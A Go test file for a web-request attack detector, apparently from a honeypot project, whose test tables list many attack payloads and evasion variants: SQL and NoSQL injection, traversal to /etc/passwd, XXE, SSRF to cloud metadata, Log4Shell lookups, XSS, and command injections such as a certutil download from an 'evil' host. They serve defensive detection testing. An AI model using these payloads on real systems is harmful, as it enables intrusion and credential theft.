package main

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"mime/multipart"
	"net/http"
	"net/url"
	"strings"
	"testing"
	"unicode/utf8"
)

// Keep binary uploads separate from the text fields and original filename
func multipartDetectionFixture(t *testing.T, filename, value string) detectionInput {
	t.Helper()
	var body bytes.Buffer
	writer := multipart.NewWriter(&body)
	file, err := writer.CreateFormFile("upload", filename)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := file.Write([]byte{0xff, 0x00, 0xfe}); err != nil {
		t.Fatal(err)
	}
	if err := writer.WriteField("q", value); err != nil {
		t.Fatal(err)
	}
	if err := writer.Close(); err != nil {
		t.Fatal(err)
	}
	return detectionInput{Body: body.String(), Header: http.Header{"Content-Type": {writer.FormDataContentType()}}}
}

// Apply query escaping repeatedly
func repeatedlyEscapeQuery(value string, passes int) string {
	for range passes {
		value = url.QueryEscape(value)
	}
	return value
}

// Apply Base64 encoding repeatedly
func repeatedlyEncodeBase64(value string, passes int) string {
	for range passes {
		value = base64.StdEncoding.EncodeToString([]byte(value))
	}
	return value
}

// Encode an ASCII fixture as UTF-16 for request inspection
func encodeUTF16Fixture(value string, order binary.ByteOrder, withBOM bool) []byte {
	offset := 0
	if withBOM {
		offset = 2
	}
	encoded := make([]byte, offset+len(value)*2)
	if withBOM && order == binary.LittleEndian {
		encoded[0], encoded[1] = 0xff, 0xfe
	} else if withBOM {
		encoded[0], encoded[1] = 0xfe, 0xff
	}
	for index, current := range []byte(value) {
		order.PutUint16(encoded[offset+index*2:], uint16(current))
	}
	return encoded
}

// Encode an ASCII fixture as UTF-32 for request inspection
func encodeUTF32Fixture(value string, order binary.ByteOrder, withBOM bool) []byte {
	offset := 0
	if withBOM {
		offset = 4
	}
	encoded := make([]byte, offset+len(value)*4)
	if withBOM && order == binary.LittleEndian {
		copy(encoded, []byte{0xff, 0xfe, 0x00, 0x00})
	} else if withBOM {
		copy(encoded, []byte{0x00, 0x00, 0xfe, 0xff})
	}
	for index, current := range []byte(value) {
		order.PutUint32(encoded[offset+index*4:], uint32(current))
	}
	return encoded
}

// Check one attack class without relying on detail text
func hasDetectionType(detections []detection, attackType string) bool {
	for _, detection := range detections {
		if detection.AttackType == attackType {
			return true
		}
	}
	return false
}

// Return stable class names for ordering checks
func detectionTypes(detections []detection) []string {
	types := make([]string, 0, len(detections))
	for _, detection := range detections {
		types = append(types, detection.AttackType)
	}
	return types
}

// Check the main structural signatures and their confidence
func TestDetectAttack(t *testing.T) {
	tests := []struct {
		name       string
		path       string
		query      string
		body       string
		attackType string
		confidence confidence
	}{
		{name: "SQL injection", path: "/api/v1/auth", body: "u=' OR 1=1 --", attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "double-encoded traversal", path: "/", query: "p=..%252F..%252Fetc%252Fpasswd", attackType: "Path Traversal", confidence: confidenceHigh},
		{name: "XML external entity", path: "/", body: `<!ENTITY x SYSTEM "file:///etc/passwd">`, attackType: "XML Entity", confidence: confidenceHigh},
		{name: "command injection", path: "/", query: "cmd=whoami%20%26%26%20id", attackType: "Command Injection", confidence: confidenceHigh},
		{name: "SSRF", path: "/", query: "url=http://169.254.169.254/latest/meta-data/", attackType: "SSRF", confidence: confidenceHigh},
		{name: "file inclusion", path: "/", query: "file=php://filter/resource=/etc/passwd", attackType: "LFI/RFI", confidence: confidenceHigh},
		{name: "benign request", path: "/products", query: "next=release-notes", body: "color=blue", attackType: ""},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			detections := detectAttacks(detectionInput{
				Path:     test.path,
				RawQuery: test.query,
				Body:     test.body,
				Header:   http.Header{"Content-Type": []string{"application/x-www-form-urlencoded"}},
			})
			if test.attackType == "" {
				if len(detections) != 0 {
					t.Fatalf("detectAttacks() = %+v, want no detection", detections)
				}
				return
			}
			if len(detections) != 1 || detections[0].AttackType != test.attackType {
				t.Fatalf("detectAttacks() = %+v, want one %q detection", detections, test.attackType)
			}
			if detections[0].Confidence != test.confidence {
				t.Fatalf("confidence = %q, want %q", detections[0].Confidence, test.confidence)
			}
		})
	}
}

// Cover common evasions without relaxing normalization limits
func TestDetectAttacksCoversCommonEvasions(t *testing.T) {
	tests := []struct {
		name       string
		input      detectionInput
		attackType string
	}{
		{
			name:       "malformed escape beside triple-encoded traversal",
			input:      detectionInput{Path: "/", RawQuery: "noise=%ZZ&p=..%25252f..%25252fetc%25252fpasswd"},
			attackType: "Path Traversal",
		},
		{
			name:       "legacy unicode traversal",
			input:      detectionInput{Path: "/", RawQuery: "p=..%uFF0F..%uFF0Fetc%uFF0Fpasswd"},
			attackType: "Path Traversal",
		},
		{
			name:       "comment-obfuscated union select",
			input:      detectionInput{Path: "/", RawQuery: "id=1%20UN/**/ION%20ALL%20SEL/**/ECT%20password%20FROM%20users"},
			attackType: "SQL Injection",
		},
		{
			name:       "numeric SQL tautology",
			input:      detectionInput{Path: "/", RawQuery: "id=1%20OR%201=1"},
			attackType: "SQL Injection",
		},
		{
			name:       "PostgreSQL time delay",
			input:      detectionInput{Path: "/", RawQuery: "id=1%3BSELECT%20pg_sleep(5)"},
			attackType: "SQL Injection",
		},
		{
			name:       "MySQL executable comment",
			input:      detectionInput{Path: "/", RawQuery: "id=1/*!50000UNION%20SELECT*/password%20FROM%20users"},
			attackType: "SQL Injection",
		},
		{
			name:       "public external XML entity",
			input:      detectionInput{Path: "/", Body: `<!ENTITY % ext PUBLIC "-//example//DTD" "https://example.test/evil.dtd">`},
			attackType: "XML Entity",
		},
		{
			name: "amplifying XML entities",
			input: detectionInput{Path: "/", Body: `<!DOCTYPE x [
				<!ENTITY a "ha">
				<!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
				<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">
				<!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">
				<!ENTITY e "&d;&d;&d;&d;&d;&d;&d;&d;&d;&d;">
				<!ENTITY f "&e;&e;&e;&e;&e;&e;&e;&e;&e;&e;">
			]>`},
			attackType: "XML Entity",
		},
		{
			name:       "cyclic XML entities",
			input:      detectionInput{Path: "/", Body: `<!DOCTYPE x [<!ENTITY a "&b;"><!ENTITY b "&a;">]>`},
			attackType: "XML Entity",
		},
		{
			name:       "external XML doctype",
			input:      detectionInput{Path: "/", Body: `<!DOCTYPE x SYSTEM "https://example.test/evil.dtd">`},
			attackType: "XML Entity",
		},
		{
			name:       "XInclude file target",
			input:      detectionInput{Path: "/", Body: `<xi:include href="file:///etc/passwd" parse="text"/>`},
			attackType: "XML Entity",
		},
		{
			name:       "newline command separator",
			input:      detectionInput{Path: "/", RawQuery: "value=hello%0Apowershell%20-enc%20AAAA"},
			attackType: "Command Injection",
		},
		{
			name:       "direct JSON command parameter",
			input:      detectionInput{Path: "/", Body: `{"cmd":"bash"}`},
			attackType: "Command Injection",
		},
		{
			name:       "shell whitespace obfuscation",
			input:      detectionInput{Path: "/", RawQuery: "value=ok%3B%24%7BIFS%7Dwhoami"},
			attackType: "Command Injection",
		},
		{
			name:       "shell whitespace after command",
			input:      detectionInput{Path: "/", RawQuery: "value=ok%3Bcat%24%7BIFS%7D%2Fetc%2Fpasswd"},
			attackType: "Command Injection",
		},
		{
			name:       "positional shell whitespace after command",
			input:      detectionInput{Path: "/", RawQuery: "value=ok%3Bcat%24IFS%249%2Fetc%2Fpasswd"},
			attackType: "Command Injection",
		},
		{
			name:       "input redirection after command",
			input:      detectionInput{Path: "/", RawQuery: "value=ok%3Bcat%3C%2Fetc%2Fpasswd"},
			attackType: "Command Injection",
		},
		{
			name:       "output redirection after command",
			input:      detectionInput{Path: "/", RawQuery: "value=ok%3Bid%3E%2Ftmp%2Fresult"},
			attackType: "Command Injection",
		},
		{
			name:       "single ampersand command separator",
			input:      detectionInput{Path: "/", RawQuery: "value=ok%26whoami"},
			attackType: "Command Injection",
		},
		{
			name:       "IPv6 loopback SSRF",
			input:      detectionInput{Path: "/", Body: `{"url":"http://[::1]/admin"}`},
			attackType: "SSRF",
		},
		{
			name: "escaped JSON SSRF",
			input: detectionInput{
				Path:   "/",
				Body:   `{"url":"http:\/\/127.0.0.1\/admin"}`,
				Header: http.Header{"Content-Type": []string{"application/json; charset=utf-8"}},
			},
			attackType: "SSRF",
		},
		{
			name:       "Azure IMDS SSRF",
			input:      detectionInput{Path: "/", RawQuery: "url=http://169.254.169.254/metadata/identity/oauth2/token"},
			attackType: "SSRF",
		},
		{
			name:       "Azure WireServer SSRF",
			input:      detectionInput{Path: "/", RawQuery: "url=http://168.63.129.16/?comp=versions"},
			attackType: "SSRF",
		},
		{
			name:       "decimal IPv4 SSRF",
			input:      detectionInput{Path: "/", RawQuery: "url=http://2130706433/admin"},
			attackType: "SSRF",
		},
		{
			name:       "short IPv4 SSRF",
			input:      detectionInput{Path: "/", RawQuery: "url=http://127.1/admin"},
			attackType: "SSRF",
		},
		{
			name:       "hexadecimal IPv4 SSRF",
			input:      detectionInput{Path: "/", RawQuery: "url=http://0x7f000001/admin"},
			attackType: "SSRF",
		},
		{
			name:       "localhost with trailing dot",
			input:      detectionInput{Path: "/", RawQuery: "url=http://localhost./admin"},
			attackType: "SSRF",
		},
		{
			name:       "carrier-grade internal SSRF",
			input:      detectionInput{Path: "/", RawQuery: "url=http://100.100.100.200/latest/meta-data"},
			attackType: "SSRF",
		},
		{
			name:       "encoded loopback hostname SSRF",
			input:      detectionInput{Path: "/", RawQuery: "url=http://127.0.0.1.nip.io/admin"},
			attackType: "SSRF",
		},
		{
			name:       "local file shadow",
			input:      detectionInput{Path: "/", RawQuery: "file=/etc/shadow"},
			attackType: "LFI/RFI",
		},
		{
			name:       "generic local file query",
			input:      detectionInput{Path: "/", RawQuery: "q=/etc/passwd"},
			attackType: "LFI/RFI",
		},
		{
			name:       "direct sensitive path",
			input:      detectionInput{Path: "/etc/passwd"},
			attackType: "LFI/RFI",
		},
		{
			name:       "generic local file JSON value",
			input:      detectionInput{Path: "/", Body: `{"q":"/proc/self/environ"}`},
			attackType: "LFI/RFI",
		},
		{
			name: "Windows local file",
			input: detectionInput{
				Path:     "/",
				Body:     `file=C:%5CWindows%5Cwin.ini`,
				Header:   http.Header{"Content-Type": []string{"application/x-www-form-urlencoded"}},
				RawQuery: "",
			},
			attackType: "LFI/RFI",
		},
		{
			name: "escaped JSON Windows file",
			input: detectionInput{
				Path:   "/",
				Body:   `{"file":"C:\\Windows\\win.ini"}`,
				Header: http.Header{"Content-Type": []string{"application/problem+json"}},
			},
			attackType: "LFI/RFI",
		},
		{
			name:       "remote file inclusion",
			input:      detectionInput{Path: "/", RawQuery: "page=https://evil.example/shell.txt"},
			attackType: "LFI/RFI",
		},
		{
			name: "traversal in rewrite header",
			input: detectionInput{
				Path:   "/",
				Header: http.Header{"X-Original-Url": []string{"/..%2f..%2fetc/passwd"}},
			},
			attackType: "Path Traversal",
		},
		{
			name: "traversal after long header prefix",
			input: detectionInput{
				Path:   "/",
				Header: http.Header{"X-Original-Url": []string{strings.Repeat("a", maxHeaderBytes+512) + "/../etc/passwd"}},
			},
			attackType: "Path Traversal",
		},
		{
			name: "traversal in repeated header value",
			input: detectionInput{
				Path: "/",
				Header: http.Header{"X-Original-Url": []string{
					strings.Repeat("a", 1024),
					"/../etc/passwd",
				}},
			},
			attackType: "Path Traversal",
		},
		{
			name: "traversal in accepted header suffix",
			input: detectionInput{
				Path:   "/",
				Header: http.Header{"X-Original-Url": []string{strings.Repeat("a", maxHeaderBytes-256) + "/../etc/passwd"}},
			},
			attackType: "Path Traversal",
		},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			detections := detectAttacks(test.input)
			if len(detections) != 1 || detections[0].AttackType != test.attackType {
				t.Fatalf("detectAttacks() = %+v, want one %q detection", detections, test.attackType)
			}
		})
	}
}

// Keep request fields separate during signature matching
func TestDetectAttacksKeepsIndependentSourcesIndependent(t *testing.T) {
	tests := []detectionInput{
		{Path: "/preview/127.0.0.1", Body: "url=https://example.com/release"},
		{Path: "/", RawQuery: "next=https://example.com/releases", Body: "color=blue"},
		{Path: "/", RawQuery: "category=tools&id=42"},
		{Path: "/", RawQuery: "image=data:text/plain,hello"},
		{Path: "/", Body: `<!DOCTYPE note [<!ENTITY writer "Donald Duck">]>`},
		{Path: "/", Body: `<!DOCTYPE doc [<!ENTITY company "Acme"><!ENTITY footer "&company; copyright">]>`},
		{
			Path:   "/",
			Body:   `{"message":"safe,\"url\":\"http:\/\/127.0.0.1\/admin\""}`,
			Header: http.Header{"Content-Type": []string{"application/json"}},
		},
		{Path: "/", RawQuery: "value=ok;catalog=/srv/index"},
		{Path: "/", RawQuery: "value=ok;identity=public"},
		{Path: "/", RawQuery: "url=http://8.8.8.8/status"},
		{Path: "/", RawQuery: "url=http://0x/status"},
		{
			Path: "/",
			Header: http.Header{
				"Cookie":     []string{"theme=dark; release=stable", "id=1 UN/*", "*/ION SELECT password"},
				"Referer":    []string{"https://example.test/docs?id=42"},
				"User-Agent": []string{"Mozilla/5.0 ghoney-docs"},
			},
		},
	}

	for _, input := range tests {
		if detections := detectAttacks(input); len(detections) != 0 {
			t.Fatalf("benign input produced detections: %+v", detections)
		}
	}
}

// Keep normalization work bounded for every source
func TestDetectionNormalizationStaysBounded(t *testing.T) {
	for _, value := range []string{
		strings.Repeat("%2525", maxDetectionSourceSize),
		repeatedlyEscapeQuery("a  b", maxNormalizationVariants-1),
	} {
		variants := normalizeDetectionVariants(value, true)
		if len(variants) > maxNormalizationVariants {
			t.Fatalf("variant count = %d, want at most %d", len(variants), maxNormalizationVariants)
		}
		for _, variant := range variants {
			if len(variant) > maxCanonicalSourceSize {
				t.Fatalf("variant length = %d, want at most %d", len(variant), maxCanonicalSourceSize)
			}
		}
	}
}

// Make sure an early safe parameter cannot hide a later target
func TestDetectionScansEveryAssignment(t *testing.T) {
	tests := []struct {
		name       string
		prefix     string
		malicious  string
		attackType string
	}{
		{
			name:       "SSRF after repeated URLs",
			prefix:     "url=https://example.test/status",
			malicious:  "url=http://127.0.0.1/admin",
			attackType: "SSRF",
		},
		{
			name:       "file inclusion after repeated files",
			prefix:     "file=release-notes.txt",
			malicious:  "file=/etc/passwd",
			attackType: "LFI/RFI",
		},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			query := strings.Repeat(test.prefix+"&", 32) + test.malicious
			detections := detectAttacks(detectionInput{Path: "/", RawQuery: query})
			if !hasDetectionType(detections, test.attackType) {
				t.Fatalf("detectAttacks() missed %q after repeated assignments", test.attackType)
			}
		})
	}
}

// Inspect the query tail accepted beyond MaxHeaderBytes
func TestDetectionCoversTheAcceptedQueryTail(t *testing.T) {
	tests := []struct {
		name    string
		padding string
	}{
		{name: "ASCII padding", padding: strings.Repeat("a", maxHeaderBytes+512)},
		{name: "invalid UTF-8 padding", padding: strings.Repeat(string([]byte{0xff}), maxHeaderBytes+512)},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			query := "padding=" + test.padding + "&url=http://127.0.0.1/admin"
			if len(query) >= maxDetectionSourceSize {
				t.Fatalf("test query is %d bytes, want less than %d", len(query), maxDetectionSourceSize)
			}
			detections := detectAttacks(detectionInput{Path: "/", RawQuery: query})
			if !hasDetectionType(detections, "SSRF") {
				t.Fatal("detectAttacks() missed SSRF at the end of an accepted query")
			}
		})
	}
}

// Keep every attack family found in a mixed request
func TestDetectAttacksReturnsDistinctClasses(t *testing.T) {
	detections := detectAttacks(detectionInput{
		Path:     "/",
		RawQuery: "p=../../etc/passwd&id=1%20UNION%20SELECT%20password%20FROM%20users&cmd=whoami%26%26id&file=php://filter/resource=/etc/passwd",
	})
	got := detectionTypes(detections)
	want := []string{"Path Traversal", "SQL Injection", "Command Injection", "LFI/RFI"}
	if strings.Join(got, ",") != strings.Join(want, ",") {
		t.Fatalf("detection types = %v, want %v", got, want)
	}
}

// Check confidence for clear and ambiguous variants
func TestDetectionConfidence(t *testing.T) {
	tests := []struct {
		name       string
		input      detectionInput
		attackType string
		confidence confidence
	}{
		{name: "explicit XSS tag", input: detectionInput{Path: "/", RawQuery: "q=%253Cscript%253Ealert(1)%253C/script%253E"}, attackType: "XSS", confidence: confidenceHigh},
		{name: "standalone XSS event handler", input: detectionInput{Path: "/", Body: `onerror=alert(1)`}, attackType: "XSS", confidence: confidenceHigh},
		{name: "extended XSS event handler", input: detectionInput{Path: "/", Body: `<div onbeforetoggle=alert(1)>`}, attackType: "XSS", confidence: confidenceHigh},
		{name: "body XSS event handler", input: detectionInput{Path: "/", Body: `<body onload=alert(1)>`}, attackType: "XSS", confidence: confidenceHigh},
		{name: "isolated JavaScript URI", input: detectionInput{Path: "/", RawQuery: "next=javascript%3Aalert(1)"}, attackType: "XSS", confidence: confidenceMedium},
		{name: "Base64 HTML data URI", input: detectionInput{Path: "/", RawQuery: "q=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="}, attackType: "XSS", confidence: confidenceHigh},
		{name: "VBScript URI", input: detectionInput{Path: "/", RawQuery: "next=vbscript%3Amsgbox(1)"}, attackType: "XSS", confidence: confidenceMedium},
		{name: "plain JNDI lookup", input: detectionInput{Path: "/", Header: http.Header{"User-Agent": []string{`${jndi:ldap://127.0.0.1/a}`}}}, attackType: "JNDI Injection", confidence: confidenceHigh},
		{name: "bare JNDI protocol", input: detectionInput{Path: "/", Header: http.Header{"User-Agent": []string{`jndi:ldap://127.0.0.1/a`}}}, attackType: "JNDI Injection", confidence: confidenceMedium},
		{name: "obfuscated JNDI lookup", input: detectionInput{Path: "/", RawQuery: `q=${${lower:j}${upper:n}${::-d}${::-i}:ldap://example.com/a}`}, attackType: "JNDI Injection", confidence: confidenceHigh},
		{name: "executable JSON NoSQL operator", input: detectionInput{Path: "/", Body: `{"$where":"this.active"}`}, attackType: "NoSQL Injection", confidence: confidenceHigh},
		{name: "comparison JSON NoSQL operator", input: detectionInput{Path: "/", Body: `{"age":{"$gte":18}}`}, attackType: "NoSQL Injection", confidence: confidenceMedium},
		{name: "bracket query NoSQL operator", input: detectionInput{Path: "/", RawQuery: "user%5B%24ne%5D=guest"}, attackType: "NoSQL Injection", confidence: confidenceMedium},
		{name: "dotted form NoSQL operator", input: detectionInput{Path: "/", Body: "filter.%24function=return+true", Header: http.Header{"Content-Type": []string{"application/x-www-form-urlencoded"}}}, attackType: "NoSQL Injection", confidence: confidenceHigh},
		{name: "SQL comment tail", input: detectionInput{RawQuery: "q=x'--"}, attackType: "SQL Injection", confidence: confidenceMedium},
		{name: "numeric SQL tautology", input: detectionInput{Path: "/", RawQuery: "id=1%20OR%201=1"}, attackType: "SQL Injection", confidence: confidenceMedium},
		{name: "truncated quoted SQL tautology", input: detectionInput{Path: "/", Body: `' or '1'='1`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "parenthesized truncated SQL tautology", input: detectionInput{Path: "/", Body: `') or ('1'='1`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "parenthesized union select", input: detectionInput{Path: "/", RawQuery: "id=1+union(select+password+from+users)"}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "standalone SQL sleep", input: detectionInput{Path: "/", Body: "sleep(100)"}, attackType: "SQL Injection", confidence: confidenceMedium},
		{name: "ambiguous short command", input: detectionInput{Path: "/", RawQuery: "value=ok%3Bid"}, attackType: "Command Injection", confidence: confidenceMedium},
		{name: "explicit command after separator", input: detectionInput{Path: "/", RawQuery: "value=ok%3Bcurl%20http%3A%2F%2Fexample.com%2Fp"}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "structured command chain", input: detectionInput{Path: "/", RawQuery: "value=ok%26%26id"}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "command assignment", input: detectionInput{Path: "/", Body: `{"cmd":"id"}`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "shell substitution", input: detectionInput{Path: "/", RawQuery: "value=%24%28id%29"}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "standalone style tag", input: detectionInput{Path: "/", Body: "use a <style> tag"}, attackType: "XSS", confidence: confidenceMedium},
		{name: "split JavaScript scheme", input: detectionInput{Path: "/", RawQuery: "next=java%09script%3Aalert(1)"}, attackType: "XSS", confidence: confidenceMedium},
		{name: "environment default JNDI lookup", input: detectionInput{Path: "/", RawQuery: `q=${env:GHONEY_MISSING_VALUE:-j}ndi:ldap://example.com/a`}, attackType: "JNDI Injection", confidence: confidenceHigh},
		{name: "explicit fetch SSRF", input: detectionInput{Path: "/", RawQuery: "fetch=http:///169.254.169.254/latest"}, attackType: "SSRF", confidence: confidenceHigh},
		{name: "ambiguous host SSRF", input: detectionInput{Path: "/", RawQuery: `host=http:\\169.254.169.254/admin`}, attackType: "SSRF", confidence: confidenceMedium},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			detections := detectAttacks(test.input)
			for _, found := range detections {
				if found.AttackType == test.attackType {
					if found.Confidence != test.confidence {
						t.Fatalf("confidence = %q, want %q", found.Confidence, test.confidence)
					}
					return
				}
			}
			t.Fatalf("missing %q detection in %+v", test.attackType, detections)
		})
	}
}

// Cover common signature evasions
func TestDetectionCoversKnownEvasions(t *testing.T) {
	tests := []struct {
		name       string
		input      detectionInput
		attackType string
		confidence confidence
	}{
		{name: "SQL greater-than comparison", input: detectionInput{Path: "/", RawQuery: `u=admin' OR 2>1 --`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "SQL not-equal comparison", input: detectionInput{Path: "/", RawQuery: `u=admin' OR 1<>2 --`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "SQL XOR connector", input: detectionInput{Path: "/", RawQuery: `u=admin' XOR 1=1 --`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "SQL symbolic quoted OR", input: detectionInput{Path: "/", RawQuery: `u=admin' || '1'='1`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "SQL symbolic numeric OR", input: detectionInput{Path: "/", RawQuery: `u=admin' || 1=1`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "SQL connector without whitespace", input: detectionInput{Path: "/", RawQuery: `u='or'1'='1`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "quadruple percent SQL", input: detectionInput{Path: "/", RawQuery: `u=%25252527%25252520OR%252525201=1`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "split quadruple percent SQL", input: detectionInput{Path: "/", RawQuery: `u=%25%32%35%32%35%32%35%32%37%20OR%201=1`}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "SQL CASE condition", input: detectionInput{Path: "/", RawQuery: `u=admin' AND (CASE WHEN 1=1 THEN 1 ELSE 0 END)`}, attackType: "SQL Injection", confidence: confidenceMedium},
		{name: "SQL IF condition", input: detectionInput{Path: "/", RawQuery: `u=1' AND IF(1,1,1)`}, attackType: "SQL Injection", confidence: confidenceMedium},
		{name: "SQL HAVING condition", input: detectionInput{Path: "/", RawQuery: `u=admin' HAVING 1=1 --`}, attackType: "SQL Injection", confidence: confidenceMedium},
		{name: "JSON SQL comparison", input: detectionInput{Path: "/", Body: `{"u":"admin' OR 2>1 --"}`, Header: http.Header{"Content-Type": []string{"application/json"}}}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "generic command probe", input: detectionInput{Path: "/", RawQuery: `c=whoami`}, attackType: "Command Injection", confidence: confidenceMedium},
		{name: "echo command assignment", input: detectionInput{Path: "/", RawQuery: `cmd=echo pwned`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "chmod substitution", input: detectionInput{Path: "/", RawQuery: `x=$(chmod 4777 /bin/bash)`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "SSH substitution", input: detectionInput{Path: "/", RawQuery: `x=$(ssh attacker@evil.com)`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "echo separator", input: detectionInput{Path: "/", RawQuery: `x=;echo pwned`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "ipconfig separator", input: detectionInput{Path: "/", RawQuery: `x=;ipconfig /all`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "certutil separator", input: detectionInput{Path: "/", RawQuery: `x=x&certutil -urlcache -f http://evil/x`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "wmic pipe", input: detectionInput{Path: "/", RawQuery: `x=|wmic process get name`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "empty shell quotes", input: detectionInput{Path: "/", RawQuery: `x=;who''ami`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "balanced terminal shell quote", input: detectionInput{Path: "/", RawQuery: `x=;c'u'r'l' evil.com`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "node separator", input: detectionInput{Path: "/", RawQuery: `x=;node -e '1'`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "encoded newline echo", input: detectionInput{Path: "/", RawQuery: `x=%250Aecho%20pwned`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "image SSRF sink", input: detectionInput{Path: "/", RawQuery: `img=http://169.254.169.254/latest/meta-data/`}, attackType: "SSRF", confidence: confidenceMedium},
		{name: "feed SSRF sink", input: detectionInput{Path: "/", RawQuery: `feed=http://169.254.169.254/latest/meta-data/`}, attackType: "SSRF", confidence: confidenceMedium},
		{name: "short SSRF sink", input: detectionInput{Path: "/", RawQuery: `u=http://127.0.0.1:6379/`}, attackType: "SSRF", confidence: confidenceMedium},
		{name: "site SSRF sink", input: detectionInput{Path: "/", RawQuery: `site=http://169.254.169.254/latest`}, attackType: "SSRF", confidence: confidenceMedium},
		{name: "SSH SSRF scheme", input: detectionInput{Path: "/", RawQuery: `url=ssh://127.0.0.1:22`}, attackType: "SSRF", confidence: confidenceMedium},
		{name: "WebSocket SSRF scheme", input: detectionInput{Path: "/", RawQuery: `url=ws://127.0.0.1:8080`}, attackType: "SSRF", confidence: confidenceMedium},
		{name: "single-label SSRF host", input: detectionInput{Path: "/", RawQuery: `url=http://vault:8200/ui`}, attackType: "SSRF", confidence: confidenceMedium},
		{name: "UNC-like SSRF target", input: detectionInput{Path: "/", RawQuery: `url=\\127.0.0.1\c$`}, attackType: "SSRF", confidence: confidenceHigh},
		{name: "relative Windows file", input: detectionInput{Path: "/", RawQuery: `file=windows/win.ini`}, attackType: "LFI/RFI", confidence: confidenceHigh},
		{name: "relative Unix file", input: detectionInput{Path: "/", RawQuery: `file=etc/passwd`}, attackType: "LFI/RFI", confidence: confidenceHigh},
		{name: "UNC file inclusion", input: detectionInput{Path: "/", RawQuery: `file=\\evil.com\share\shell.php`}, attackType: "LFI/RFI", confidence: confidenceHigh},
		{name: "Unix group file", input: detectionInput{Path: "/", RawQuery: `file=/etc/group`}, attackType: "LFI/RFI", confidence: confidenceHigh},
		{name: "shell history file", input: detectionInput{Path: "/", RawQuery: `file=/root/.bash_history`}, attackType: "LFI/RFI", confidence: confidenceHigh},
		{name: "environment file", input: detectionInput{Path: "/", RawQuery: `file=.env`}, attackType: "LFI/RFI", confidence: confidenceHigh},
		{name: "XSS applet tag", input: detectionInput{Path: "/", RawQuery: `q=<applet code=Xss.class>`}, attackType: "XSS", confidence: confidenceHigh},
		{name: "XSS base tag", input: detectionInput{Path: "/", RawQuery: `q=<base href=//evil.com/>`}, attackType: "XSS", confidence: confidenceMedium},
		{name: "XSS form tag", input: detectionInput{Path: "/", RawQuery: `q=<form action=//evil.com/><button>`}, attackType: "XSS", confidence: confidenceMedium},
		{name: "multi-character case JNDI", input: detectionInput{Path: "/", Header: http.Header{"User-Agent": []string{`${${lower:jn}${lower:di}:ldap://127.0.0.1/a}`}}}, attackType: "JNDI Injection", confidence: confidenceHigh},
		{name: "named-default JNDI", input: detectionInput{Path: "/", Header: http.Header{"User-Agent": []string{`${j${k:-n}di:ldap://127.0.0.1/a}`}}}, attackType: "JNDI Injection", confidence: confidenceHigh},
		{name: "multi-character environment JNDI", input: detectionInput{Path: "/", Header: http.Header{"User-Agent": []string{`${${env:X:-jn}di:ldap://127.0.0.1/a}`}}}, attackType: "JNDI Injection", confidence: confidenceHigh},
		{name: "NoSQL OR query", input: detectionInput{Path: "/", RawQuery: `user[$or][0]=a`}, attackType: "NoSQL Injection", confidence: confidenceMedium},
		{name: "NoSQL expression query", input: detectionInput{Path: "/", RawQuery: `user[$expr]=x`}, attackType: "NoSQL Injection", confidence: confidenceMedium},
		{name: "NoSQL modulo query", input: detectionInput{Path: "/", RawQuery: `user[$mod]=[0,1]`}, attackType: "NoSQL Injection", confidence: confidenceMedium},
		{name: "NoSQL OR JSON", input: detectionInput{Path: "/", Body: `{"$or":[{"user":"a"},{"pass":"b"}]}`}, attackType: "NoSQL Injection", confidence: confidenceMedium},
		{name: "SQL in forwarding header", input: detectionInput{Path: "/", Header: http.Header{"X-Forwarded-For": []string{`admin' OR 1=1--`}}}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "JNDI in forwarding header", input: detectionInput{Path: "/", Header: http.Header{"X-Forwarded-For": []string{`${jndi:ldap://127.0.0.1/a}`}}}, attackType: "JNDI Injection", confidence: confidenceHigh},
		{name: "SQL in Basic token", input: detectionInput{Path: "/", Header: http.Header{"Authorization": []string{`Basic JyBPUiAxPTEtLQ==`}}}, attackType: "SQL Injection", confidence: confidenceHigh},
		{name: "nested HTML entities", input: detectionInput{Path: "/", RawQuery: `q=&amp;amp;amp;lt;script&amp;amp;amp;gt;alert(1)&amp;amp;amp;lt;/script&amp;amp;amp;gt;`}, attackType: "XSS", confidence: confidenceHigh},
		{name: "legacy overlong UTF-8", input: detectionInput{Path: "/..\xc0\xafetc/passwd"}, attackType: "Path Traversal", confidence: confidenceHigh},
